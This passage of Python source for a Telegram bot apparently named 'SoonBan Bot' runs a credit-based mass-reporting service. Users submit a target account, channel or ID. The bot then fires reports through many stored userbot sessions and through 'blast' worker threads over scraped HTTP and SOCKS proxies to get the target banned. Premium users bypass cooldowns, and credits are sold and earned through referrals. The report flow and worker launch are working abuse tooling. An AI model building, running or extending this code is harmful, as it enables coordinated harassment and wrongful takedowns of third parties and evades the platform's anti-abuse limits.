            f"⚠️ <b>{sc('ALREADY REDEEMED')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"{sc('You already used this code.')}",
            parse_mode="HTML", reply_markup=back_kb(),
        )
        return

    if len(entry.get("used_by", [])) >= entry.get("max_uses", 1):
        await msg.answer(
            f"🔒 <b>{sc('CODE EXPIRED')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"{sc('This code has reached its max usage limit.')}",
            parse_mode="HTML", reply_markup=back_kb(),
        )
        return

    credits = entry.get("credits", 0)
    user    = get_user(db, uid)
    user["credits"] += credits
    entry.setdefault("used_by", []).append(str(uid))
    db["redeem_codes"][code] = entry
    save_user(db, uid, user)
    save_db(db)

    name = msg.from_user.first_name or "User"
    await msg.answer(
        f"✅ <b>{sc('CODE REDEEMED!')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"🎟  <b>{sc('Code')}</b>     »  <code>{code}</code>\n"
        f"💳  <b>{sc('Credits')}</b>  »  <b>+{credits}</b>\n"
        f"💰  <b>{sc('Balance')}</b>  »  <code>{user['credits']}</code>",
        parse_mode="HTML", reply_markup=back_kb(),
    )
    await send_log(
        f"🎟 <b>{sc('CODE REDEEMED')}</b>\n"
        f"👤 {name} <code>{uid}</code>\n"
        f"🔑 Code: <code>{code}</code>\n"
        f"💳 Credits: <b>+{credits}</b>"
    )


@dp.callback_query(F.data == "nav_help")
async def nav_help(cb: CallbackQuery):
    await safe_answer(cb)
    db  = get_db()
    cpr = db["settings"]["credits_per_report"]
    ref = db["settings"]["referrals_required"]
    await safe_edit(cb, HELP_TEXT(cpr, ref), back_kb())


# ══════════════════════════════════════════════════════════════
#  /refer command
# ══════════════════════════════════════════════════════════════

@dp.message(Command("refer"))
async def cmd_refer(msg: Message):
    uid  = msg.from_user.id
    db   = get_db()
    user = get_user(db, uid)
    me   = await bot.get_me()
    ref_link = f"https://t.me/{me.username}?start={uid}"
    needed   = db["settings"]["referrals_required"]
    await msg.answer(
        f"👥 <b>{sc('Your Referral Stats')}</b>\n\n"
        f"✅ {sc('Referrals:')} <b>{user['referrals']}/{needed}</b>\n"
        f"💳 {sc('Credits  :')} <b>{user['credits']}</b>\n\n"
        f"🔗 {sc('Your link:')}\n<code>{ref_link}</code>",
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"📤 {sc('Share')}", url=f"https://t.me/share/url?url={ref_link}", style="success")]
        ]),
    )


# ══════════════════════════════════════════════════════════════
#  REPORT FLOW  (with protected check)
# ══════════════════════════════════════════════════════════════

@dp.message(ReportState.waiting_username)
async def got_username(msg: Message, state: FSMContext):
    uid = msg.from_user.id
    raw = msg.text.strip().lstrip("@") if not msg.text.strip().lstrip("-").isdigit() else msg.text.strip()
    if not raw:
        await msg.answer(f"❌ {sc('Valid username ya ID bhejo.')}")
        return

    await state.clear()

    db   = get_db()
    user = get_user(db, uid)
    cpr  = db["settings"]["credits_per_report"]

    # ── BAN CHECK ─────────────────────────────────────────────
    if is_banned(uid, db):
        await msg.answer(f"🚫 <b>{sc('You are banned.')}</b>", parse_mode="HTML", reply_markup=back_kb())
        return

    # ── COOLDOWN CHECK (premium users bypass) ─────────────────
    if db["settings"].get("cooldown_enabled") and uid not in ADMIN_IDS and not is_premium(uid, db):
        cd_secs   = db["settings"].get("cooldown_seconds", 3600)
        last_ts   = user.get("last_report_ts", 0)
        elapsed   = int(time.time()) - last_ts
        remaining = cd_secs - elapsed
        if remaining > 0:
            mins = remaining // 60
            secs = remaining % 60
            await msg.answer(
                f"⏱ <b>{sc('COOLDOWN ACTIVE')}</b>\n"
                f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
                f"⌛ {sc('Wait')} <b>{mins}m {secs}s</b> {sc('before next report.')}\n\n"
                f"<i>{sc('Cooldown is set by admin.')}\n"
                f"💎 <b>{sc('Premium users bypass cooldown!')}</b></i>",
                parse_mode="HTML", reply_markup=back_kb(),
            )
            return

    # ── DAILY LIMIT CHECK ─────────────────────────────────────
    if db["settings"].get("daily_limit_enabled") and uid not in ADMIN_IDS:
        limit   = db["settings"].get("daily_limit_count", 10)
        now_ts  = int(time.time())
        # reset counter if 24h passed
        if now_ts - user.get("daily_reset_ts", 0) >= 86400:
            user["daily_used"]    = 0
            user["daily_reset_ts"] = now_ts
            save_user(db, uid, user)
        if user.get("daily_used", 0) >= limit:
            await msg.answer(
                f"📅 <b>{sc('DAILY LIMIT REACHED')}</b>\n"
                f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
                f"⚡ {sc('You have used')} <b>{limit}</b> {sc('reports today.')}\n"
                f"{sc('Come back tomorrow!')}",
                parse_mode="HTML", reply_markup=back_kb(),
            )
            return

    # ── PROTECTED CHECK ────────────────────────────────────────
    protected_list = db["settings"].get("protected_targets", [])
    if is_protected(raw, protected_list):
        await msg.answer(
            f"🛡 <b>{sc('TARGET PROTECTED')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"❌ <code>{fmt_target(raw)}</code> {sc('is a saved protected value.')}\n"
            f"{sc('Reporting on this target is not allowed.')}\n\n"
            f"─────────────────────────\n"
            f"⚠️ <i>{sc('Your action has been blocked by the owner.')}</i>",
            parse_mode="HTML",
            reply_markup=back_kb(),
        )
        return
    # ──────────────────────────────────────────────────────────

    if user["credits"] < cpr and uid not in ADMIN_IDS:
        await msg.answer(
            f"❌ <b>{sc('CREDITS KHATAM')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"💳  <b>{sc('Balance')}</b>   »  <code>{user['credits']}</code>\n"
            f"💰  <b>{sc('Required')}</b>  »  <code>{cpr}</code>\n\n"
            f"─────────────────────────\n"
            f"👥 <i>{sc('Refer karo, credits kamao!')}</i>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"💳 {sc('Buy Credits')}",  callback_data="nav_buy_credits", style="success")],
                [Btn(text=f"👥 {sc('Referral')}",     callback_data="nav_refer", style="primary")],
                [Btn(text=f"🏠 {sc('Back to Menu')}", callback_data="nav_menu", style="primary")],
            ]),
        )
        return

    # ── record cooldown ts + daily usage ─────────────────────────
    user["last_report_ts"] = int(time.time())
    user["daily_used"]     = user.get("daily_used", 0) + 1
    save_user(db, uid, user)

    # ── build per-account placeholder ────────────────────────────
    db_now   = get_db()
    acc_list = _get_all_report_sessions(uid, db_now)
    acc_stats_init = {s.get("phone", f"acc_{i+1}"): "⏳" for i, s in enumerate(acc_list)}

    # ── SESSION START — INSTANT, no waiting for proxies ──────────
    sessions[uid] = {
        "running":         True,
        "success":         0,
        "failed":          0,
        "overloaded":      0,
        "username":        raw,
        "initial_credits": user["credits"],
        "account_stats":   acc_stats_init,
        "proxy_total":     0,          # updated once proxies load
        "proxies_loading": True,       # flag — proxies still fetching
    }

    # ── Show LIVE message immediately — no stuck "fetching" screen ─
    live_msg = await msg.answer(
        LIVE_TEXT(sessions[uid], user["credits"], db["settings"]["credits_per_report"])
        + f"\n\n🌐 <i>{sc('Proxies loading in background...')}</i>",
        parse_mode="HTML",
        reply_markup=live_kb(uid),
    )
    sessions[uid]["live_msg_id"]  = live_msg.message_id
    sessions[uid]["live_chat_id"] = msg.chat.id

    # ── Fire userbot engine immediately (works without proxies too) ─
    async def _fire_userbot_report(fallback_pool_ref: list):
        try:
            await _do_report_via_userbots(raw, uid, get_db(),
                                          proxy_fallback_pool=fallback_pool_ref)
        except Exception as _e:
            print(f"[userbot report] Error: {_e}")
        finally:
            if uid in sessions and sessions[uid].get("running"):
                _db_f  = get_db()
                _u_f   = get_user(_db_f, uid)
                _cpr_f = _db_f["settings"]["credits_per_report"]
                if _u_f["credits"] < _cpr_f and uid not in ADMIN_IDS:
                    sessions[uid]["running"]        = False
                    sessions[uid]["stopped_reason"] = "no_credits"

    # shared list — proxy_bg_task populates it, userbot engine reads it live
    _shared_fallback: list[tuple] = []
    asyncio.create_task(_fire_userbot_report(_shared_fallback))

    # ── Background proxy fetch + blast launch ─────────────────────
    _proxy_enabled = db["settings"].get(
        "proxy_sources_enabled", {"http": True, "socks4": True, "socks5": True}
    )
    uname_display = msg.from_user.username or msg.from_user.first_name or str(uid)

    async def _proxy_bg_task():
        """
        Fetch proxies fully in background.
        Once done: inject into shared pool, launch blast workers,
        update session proxy_total, log to owner channel.
        Never blocks the live message.
        """
        try:
            proxies = await asyncio.wait_for(
                asyncio.get_event_loop().run_in_executor(
                    None, lambda: fetch_proxies(_proxy_enabled)
                ),
                timeout=25,
            )
        except asyncio.TimeoutError:
            proxies = {"http": [], "socks4": [], "socks5": []}

        total = sum(len(v) for v in proxies.values())

        # inject into shared fallback pool so userbot engine picks them up
        for _pt, _pl in proxies.items():
            for _px in _pl:
                _shared_fallback.append((_px, _pt))
        random.shuffle(_shared_fallback)

        # update session flags
        if uid in sessions:
            sessions[uid]["proxy_total"]     = total
            sessions[uid]["proxies_loading"] = False

        # launch blast workers NOW — all proxies simultaneously
        if total > 0 and uid in sessions and sessions[uid].get("running"):
            Thread(target=report_worker, args=(uid, raw, proxies), daemon=True).start()

        # log to owner channel
        await send_log(
            f"🔴 <b>{sc('SESSION STARTED')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"👤  <b>{sc('User')}</b>    »  @{uname_display} <code>({uid})</code>\n"
            f"🎯  <b>{sc('Target')}</b>  »  <code>{fmt_target(raw)}</code>\n"
            f"🌐  <b>{sc('Proxies')}</b> »  <code>{total}</code>\n\n"
            f"<i>{sc('Owner can cancel this session below:')}</i>",
            kb=InlineKeyboardMarkup(inline_keyboard=[
                [Btn(
                    text=f"⛔ {sc('CANCEL SESSION')}  {fmt_target(raw)}",
                    callback_data=f"owner_cancel_{uid}",
                    style="danger",
                )]
            ]),
        )

    asyncio.create_task(_proxy_bg_task())
    asyncio.create_task(auto_update(uid))


# ══════════════════════════════════════════════════════════════
#  AUTO LIVE UPDATE
# ══════════════════════════════════════════════════════════════

async def auto_update(uid: int):
    s = sessions.get(uid)
    if not s:
        return
    chat_id = s.get("live_chat_id")
    msg_id  = s.get("live_msg_id")
    if not chat_id or not msg_id:
        return

    while s.get("running"):
        await asyncio.sleep(5)
        db   = get_db()
        user = get_user(db, uid)
        try:
            await bot.edit_message_text(
                chat_id=chat_id, message_id=msg_id,
                text=LIVE_TEXT(s, user["credits"], db["settings"]["credits_per_report"]),
                parse_mode="HTML", reply_markup=live_kb(uid),
            )
        except Exception:
            pass

    db   = get_db()
    user = get_user(db, uid)

    if s.get("stopped_reason") == "no_credits":
        try:
            _me = await bot.get_me()
            ref_link = f"https://t.me/{_me.username}?start={uid}"
            await bot.send_message(
                chat_id,
                f"⚠️ <b>{sc('CREDITS KHATAM!')}</b>\n"
                f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
                f"💀 {sc('Reporting automatically stopped.')}\n\n"
                f"─────────────────────────\n"
                f"👥  <b>{sc('Earn Free Credits')}</b>\n"
                f"<i>{sc('Apna refer link share karo aur')}\n"
                f"{sc('har referral pe +1 credit pao.')}</i>\n\n"
                f"💳  <b>{sc('Buy Credits')}</b>\n"
                f"<i>{sc('Admin se directly contact karo:')}\n"
                f"<b>{ADMIN_USERNAME}</b></i>\n"
                f"─────────────────────────\n\n"
                f"🔗 {sc('Your refer link:')}\n<code>{ref_link}</code>",
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [Btn(text=f"💬 {sc('Buy Credits')} — {ADMIN_USERNAME}", url=f"https://t.me/{ADMIN_USERNAME.lstrip('@')}", style="success")],
                    [Btn(text=f"📤 {sc('Share Refer Link')}", url=f"https://t.me/share/url?url={ref_link}&text=🔥+Join+SoonBan+Bot!", style="primary")],
                    [Btn(text=f"🏠 {sc('Back to Menu')}", callback_data="nav_menu", style="primary")],
                ]),
            )
        except Exception:
            pass

    try:
        await bot.edit_message_text(
            chat_id=chat_id, message_id=msg_id,
            text=LIVE_TEXT(s, user["credits"], db["settings"]["credits_per_report"]),
            parse_mode="HTML", reply_markup=back_kb(),
        )
    except Exception:
        pass


# ══════════════════════════════════════════════════════════════
#  LIVE KB CALLBACKS
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data.startswith("stats_"))
async def cb_stats(cb: CallbackQuery):
    await safe_answer(cb)
    uid  = int(cb.data.split("_")[1])
    s    = sessions.get(uid)
    db   = get_db()
    user = get_user(db, uid)
    if not s:
        await safe_edit(cb, f"ℹ️ {sc('No session.')}", back_kb())
        return
    await safe_edit(cb, LIVE_TEXT(s, user["credits"], db["settings"]["credits_per_report"]), live_kb(uid))


@dp.callback_query(F.data.startswith("stop_"))
async def cb_stop(cb: CallbackQuery):
    await safe_answer(cb)
    uid = int(cb.data.split("_")[1])
    s   = sessions.get(uid)
    if s:
        s["running"] = False
    db   = get_db()
    user = get_user(db, uid)
    await safe_edit(cb, LIVE_TEXT(s, user["credits"], db["settings"]["credits_per_report"]) if s else sc("Stopped."), back_kb())


@dp.callback_query(F.data.startswith("owner_cancel_"))
async def owner_cancel(cb: CallbackQuery):
    """Owner cancels a user session from the log channel."""
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌ Access denied.", True); return
    await safe_answer(cb)
    uid = int(cb.data[len("owner_cancel_"):])
    s   = sessions.get(uid)
    if s and s.get("running"):
        s["running"] = False
        target = s.get("username", "?")
        await cb.message.edit_reply_markup(reply_markup=None)
        await cb.message.reply(
            f"⛔ <b>{sc('SESSION CANCELLED BY OWNER')}</b>\n"
            f"👤 UID: <code>{uid}</code>\n"
            f"🎯 Target: <code>@{target}</code>",
            parse_mode="HTML",
        )
        # notify user
        try:
            await bot.send_message(
                uid,
                f"⛔ <b>{sc('Your session was cancelled by the owner.')}</b>\n"
                f"🎯 Target: <code>@{target}</code>",
                parse_mode="HTML", reply_markup=back_kb(),
            )
        except Exception:
            pass
    else:
        await safe_answer(cb, "ℹ️ Session not running.", True)


# ══════════════════════════════════════════════════════════════
#  ADMIN PANEL
# ══════════════════════════════════════════════════════════════

def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS

def _admin_panel_msg(db: dict) -> str:
    st  = db["stats"]
    s   = db["settings"]
    act = sum(1 for s2 in sessions.values() if s2.get("running"))
    return ADMIN_PANEL_TEXT(
        st.get("total_users", 0), st.get("total_reports", 0), act,
        s["credits_per_report"],
        s.get("credits_per_token_ban", 20),
        s["referrals_required"],
        s["force_channels"],
        s.get("protected_targets", []),
        cd_on           = s.get("cooldown_enabled", False),
        cd_secs         = s.get("cooldown_seconds", 3600),
        dl_on           = s.get("daily_limit_enabled", False),
        dl_cnt          = s.get("daily_limit_count", 10),
        proxy_en        = s.get("proxy_sources_enabled"),
        banned_cnt      = len(s.get("banned_users", [])),
        premium_cnt     = len(s.get("premium_users", [])),
        daily_claim_on  = s.get("daily_claim_enabled", True),
        daily_claim_cr  = s.get("daily_claim_credits", 3),
    )

@dp.message(Command("admin"))
async def cmd_admin(msg: Message):
    if not is_admin(msg.from_user.id):
        await msg.answer(f"❌ <b>{sc('Access Denied.')}</b>", parse_mode="HTML")
        return
    db = get_db()
    await msg.answer(_admin_panel_msg(db), parse_mode="HTML", reply_markup=admin_kb())


@dp.callback_query(F.data == "nav_admin")
async def nav_admin(cb: CallbackQuery):
    """Back button from any admin sub-screen → return to admin panel."""
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌ Access denied.", True); return
    await safe_answer(cb)
    db = get_db()
    await safe_edit(cb, _admin_panel_msg(db), admin_kb())


@dp.callback_query(F.data == "adm_stats")
async def adm_stats(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌ Access denied.", True); return
    await safe_answer(cb)
    db = get_db()
    await safe_edit(cb, _admin_panel_msg(db), admin_kb())


# ─── broadcast ───────────────────────────────────────────────

@dp.callback_query(F.data == "adm_broadcast")
async def adm_broadcast_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    await safe_edit(cb, f"📢 <b>{sc('Broadcast message bhejo')}</b>\n\n{sc('Text, photo, video, document — sab support hai.')}\n\n/cancel se cancel karo.", back_kb())
    await state.set_state(AdminState.broadcast)


@dp.message(AdminState.broadcast)
async def adm_broadcast_send(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    if msg.text == "/cancel":
        await state.clear()
        await msg.answer(sc("Cancelled."))
        return
    await state.clear()
    db      = get_db()
    users   = list(db["users"].keys())
    sent    = 0
    failed  = 0
    status  = await msg.answer(f"📢 {sc('Broadcasting to')} {len(users)} {sc('users...')}")
    for uid_str in users:
        try:
            await msg.copy_to(int(uid_str))
            sent += 1
        except Exception:
            failed += 1
        await asyncio.sleep(0.05)
    await status.edit_text(
        f"📢 <b>{sc('Broadcast done!')}</b>\n\n✅ {sc('Sent:')} <b>{sent}</b>\n❌ {sc('Failed:')} <b>{failed}</b>",
        parse_mode="HTML",
    )


# ─── add credits ─────────────────────────────────────────────

@dp.callback_query(F.data == "adm_add_credits")
async def adm_add_credits_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    await safe_edit(cb, f"💳 <b>{sc('User ID bhejo')}</b> jise credits dene hain:", back_kb())
    await state.set_state(AdminState.add_credits_uid)


@dp.message(AdminState.add_credits_uid)
async def adm_add_credits_uid(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    if not msg.text.strip().isdigit():
        await msg.answer(f"❌ {sc('Valid user ID bhejo.')}")
        return
    await state.update_data(target_uid=int(msg.text.strip()))
    await msg.answer(f"💳 <b>{sc('Kitne credits add karne hain?')}</b>", parse_mode="HTML")
    await state.set_state(AdminState.add_credits_amt)


@dp.message(AdminState.add_credits_amt)
async def adm_add_credits_amt(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    data = await state.get_data()
    await state.clear()
    if not msg.text.strip().lstrip("-").isdigit():
        await msg.answer(f"❌ {sc('Valid number bhejo.')}")
        return
    amt    = int(msg.text.strip())
    target = data["target_uid"]
    db     = get_db()
    user   = get_user(db, target)
    user["credits"] += amt
    save_user(db, target, user)
    await msg.answer(
        f"✅ <b>{amt} {sc('credits add kiye')}</b>\n"
        f"👤 {sc('User:')} <code>{target}</code>\n"
        f"💳 {sc('New balance:')} <b>{user['credits']}</b>",
        parse_mode="HTML",
    )
    try:
        await bot.send_message(target, f"💳 <b>+{amt} credits added!</b>\n\n{sc('New balance:')} <b>{user['credits']}</b>", parse_mode="HTML")
    except Exception:
        pass
    await send_log(f"🟢 <b>{sc('CREDITS ADDED')}</b>\n👤 <code>{target}</code>  +<b>{amt}</b> cr  |  Bal: <b>{user['credits']}</b>")


# ─── remove credits ──────────────────────────────────────────

@dp.callback_query(F.data == "adm_rem_credits")
async def adm_rem_credits_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    await safe_edit(cb, f"💳 <b>{sc('User ID bhejo')}</b> jisse credits hatane hain:", back_kb())
    await state.set_state(AdminState.rem_credits_uid)


@dp.message(AdminState.rem_credits_uid)
async def adm_rem_credits_uid(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    if not msg.text.strip().isdigit():
        await msg.answer(f"❌ {sc('Valid user ID bhejo.')}")
        return
    await state.update_data(target_uid=int(msg.text.strip()))
    await msg.answer(f"💳 <b>{sc('Kitne credits remove karne hain?')}</b>", parse_mode="HTML")
    await state.set_state(AdminState.rem_credits_amt)


@dp.message(AdminState.rem_credits_amt)
async def adm_rem_credits_amt(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    data = await state.get_data()
    await state.clear()
    if not msg.text.strip().isdigit():
        await msg.answer(f"❌ {sc('Valid number bhejo.')}")
        return
    amt    = int(msg.text.strip())
    target = data["target_uid"]
    db     = get_db()
    user   = get_user(db, target)
    user["credits"] = max(0, user["credits"] - amt)
    save_user(db, target, user)
    await msg.answer(
        f"✅ <b>{amt} {sc('credits remove kiye')}</b>\n"
        f"👤 {sc('User:')} <code>{target}</code>\n"
        f"💳 {sc('New balance:')} <b>{user['credits']}</b>",
        parse_mode="HTML",
    )
    try:
        await bot.send_message(target, f"💳 <b>-{amt} credits deducted.</b>\n\n{sc('New balance:')} <b>{user['credits']}</b>", parse_mode="HTML")
    except Exception:
        pass
    await send_log(f"🔴 <b>{sc('CREDITS REMOVED')}</b>\n👤 <code>{target}</code>  -<b>{amt}</b> cr  |  Bal: <b>{user['credits']}</b>")


# ─── set credits per report ───────────────────────────────────

@dp.callback_query(F.data == "adm_set_cpr")
async def adm_set_cpr_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db = get_db()
    await safe_edit(cb, f"⚙️ {sc('Current:')} <b>{db['settings']['credits_per_report']}</b> credits/report\n\n{sc('Naya value bhejo:')}", back_kb())
    await state.set_state(AdminState.set_cpr)


@dp.message(AdminState.set_cpr)
async def adm_set_cpr(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    await state.clear()
    if not msg.text.strip().isdigit():
        await msg.answer(f"❌ {sc('Valid number bhejo.')}")
        return
    val = int(msg.text.strip())
    db  = get_db()
    db["settings"]["credits_per_report"] = val
    save_db(db)
    await msg.answer(f"✅ {sc('Credits per report set to')} <b>{val}</b>", parse_mode="HTML")


# ─── set min referrals ────────────────────────────────────────

@dp.callback_query(F.data == "adm_set_ref")
async def adm_set_ref_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db = get_db()
    await safe_edit(cb, f"👥 {sc('Current:')} <b>{db['settings']['referrals_required']}</b> referrals required\n\n{sc('Naya value bhejo:')}", back_kb())
    await state.set_state(AdminState.set_ref)


@dp.message(AdminState.set_ref)
async def adm_set_ref(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    await state.clear()
    if not msg.text.strip().isdigit():
        await msg.answer(f"❌ {sc('Valid number bhejo.')}")
        return
    val = int(msg.text.strip())
    db  = get_db()
    db["settings"]["referrals_required"] = val
    save_db(db)
    await msg.answer(f"✅ {sc('Min referrals set to')} <b>{val}</b>", parse_mode="HTML")


# ─── set credits per token ban ───────────────────────────────

@dp.callback_query(F.data == "adm_set_ctb")
async def adm_set_ctb_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db = get_db()
    await safe_edit(
        cb,
        f"🤖 {sc('Current:')} <b>{db['settings'].get('credits_per_token_ban', 20)}</b> credits/token ban\n\n"
        f"{sc('Naya value bhejo:')}",
        back_kb()
    )
    await state.set_state(AdminState.set_ctb)


@dp.message(AdminState.set_ctb)
async def adm_set_ctb(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    await state.clear()
    if not msg.text.strip().isdigit():
        await msg.answer(f"❌ {sc('Valid number bhejo.')}")
        return
    val = int(msg.text.strip())
    db  = get_db()
    db["settings"]["credits_per_token_ban"] = val
    save_db(db)
    await msg.answer(
        f"✅ {sc('Credits per Token Ban set to')} <b>{val}</b>",
        parse_mode="HTML",
    )


# ─── force channel add ────────────────────────────────────────

@dp.callback_query(F.data == "adm_add_fc")
async def adm_add_fc_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db = get_db()
    current = ", ".join(db["settings"]["force_channels"]) or sc("None")
    await safe_edit(cb, f"📌 {sc('Current channels:')} <b>{current}</b>\n\n{sc('Channel username bhejo (e.g.')} <code>@mychannel</code>):", back_kb())
    await state.set_state(AdminState.add_fc)


@dp.message(AdminState.add_fc)
async def adm_add_fc(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    await state.clear()
    ch  = msg.text.strip()
    if not ch.startswith("@"):
        ch = "@" + ch
    db  = get_db()
    if ch not in db["settings"]["force_channels"]:
        db["settings"]["force_channels"].append(ch)
        save_db(db)
        await msg.answer(f"✅ <b>{ch}</b> {sc('added to force join list.')}", parse_mode="HTML")
    else:
        await msg.answer(f"ℹ️ {ch} {sc('already in list.')}")


# ─── force channel remove ─────────────────────────────────────

@dp.callback_query(F.data == "adm_rem_fc")
async def adm_rem_fc_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db      = get_db()
    current = db["settings"]["force_channels"]
    if not current:
        await safe_edit(cb, f"ℹ️ {sc('No force channels set.')}", back_kb())
        return
    rows = [[Btn(text=f"🗑 {ch}", callback_data=f"rm_fc_{ch}", style="danger")] for ch in current]
    rows.append([Btn(text=f"🏠 {sc('Menu')}", callback_data="nav_menu", style="primary")])
    await safe_edit(cb, f"🗑 <b>{sc('Kaun sa channel hatana hai?')}</b>", InlineKeyboardMarkup(inline_keyboard=rows))


@dp.callback_query(F.data.startswith("rm_fc_"))
async def adm_do_rem_fc(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    ch  = cb.data[len("rm_fc_"):]
    db  = get_db()
    if ch in db["settings"]["force_channels"]:
        db["settings"]["force_channels"].remove(ch)
        save_db(db)
    await safe_edit(cb, f"✅ <b>{ch}</b> {sc('removed from force join.')}", back_kb())


# ─── user info ────────────────────────────────────────────────

@dp.callback_query(F.data == "adm_user_info")
async def adm_user_info_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    await safe_edit(cb, f"👤 <b>{sc('User ID bhejo:')}</b>", back_kb())
    await state.set_state(AdminState.user_info)


@dp.message(AdminState.user_info)
async def adm_user_info(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    await state.clear()
    if not msg.text.strip().isdigit():
        await msg.answer(f"❌ {sc('Valid user ID bhejo.')}")
        return
    uid  = int(msg.text.strip())
    db   = get_db()
    user = db["users"].get(str(uid))
    if not user:
        await msg.answer(f"❌ {sc('User nahi mila.')}")
        return
    joined = datetime.fromtimestamp(user["joined"]).strftime("%d/%m/%Y %H:%M")
    await msg.answer(
        f"<code>👤 {sc('USER INFO')}</code>\n\n"
        f"{sc('ID')}       : <code>{uid}</code>\n"
        f"{sc('Credits')}  : <b>{user['credits']}</b>\n"
        f"{sc('Referrals')}: <b>{user['referrals']}</b>\n"
        f"{sc('Reports')}  : <b>{user['total_reports']}</b>\n"
        f"{sc('Unlocked')} : <b>{'Yes' if user['unlocked'] else 'No'}</b>\n"
        f"{sc('Referred by')}: <code>{user['referred_by'] or 'None'}</code>\n"
        f"{sc('Joined')}   : <b>{joined}</b>",
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [
                Btn(text=f"💳 {sc('Add')}",    callback_data=f"quick_add_{uid}", style="success"),
                Btn(text=f"💳 {sc('Remove')}", callback_data=f"quick_rem_{uid}", style="danger"),
            ]
        ]),
    )


@dp.callback_query(F.data.startswith("quick_add_"))
async def quick_add(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    uid = int(cb.data.split("_")[2])
    await state.update_data(target_uid=uid)
    await cb.message.answer(f"💳 {sc('Kitne credits add karne hain User')} <code>{uid}</code> ko?", parse_mode="HTML")
    await state.set_state(AdminState.add_credits_amt)


@dp.callback_query(F.data.startswith("quick_rem_"))
async def quick_rem(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    uid = int(cb.data.split("_")[2])
    await state.update_data(target_uid=uid)
    await cb.message.answer(f"💳 {sc('Kitne credits remove karne hain User')} <code>{uid}</code> se?", parse_mode="HTML")
    await state.set_state(AdminState.rem_credits_amt)


# ══════════════════════════════════════════════════════════════
#  PROTECTED TARGETS — ADMIN HANDLERS  ← NEW SECTION
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "adm_add_prot")
async def adm_add_prot_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db      = get_db()
    current = db["settings"].get("protected_targets", [])
    cur_str = "\n".join(f"  • <code>{x}</code>" for x in current) if current else f"  <i>{sc('None')}</i>"
    await safe_edit(
        cb,
        f"🛡 <b>{sc('ADD PROTECTED TARGET')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"{sc('Koi bhi bhejo:')}\n"
        f"▪️ <code>@username</code>\n"
        f"▪️ <code>123456789</code> ({sc('user/channel ID')})\n"
        f"▪️ <code>t.me/something</code>\n\n"
        f"─────────────────────────\n"
        f"📋 <b>{sc('Current list:')}</b>\n{cur_str}",
        back_kb(),
    )
    await state.set_state(AdminState.add_protected)


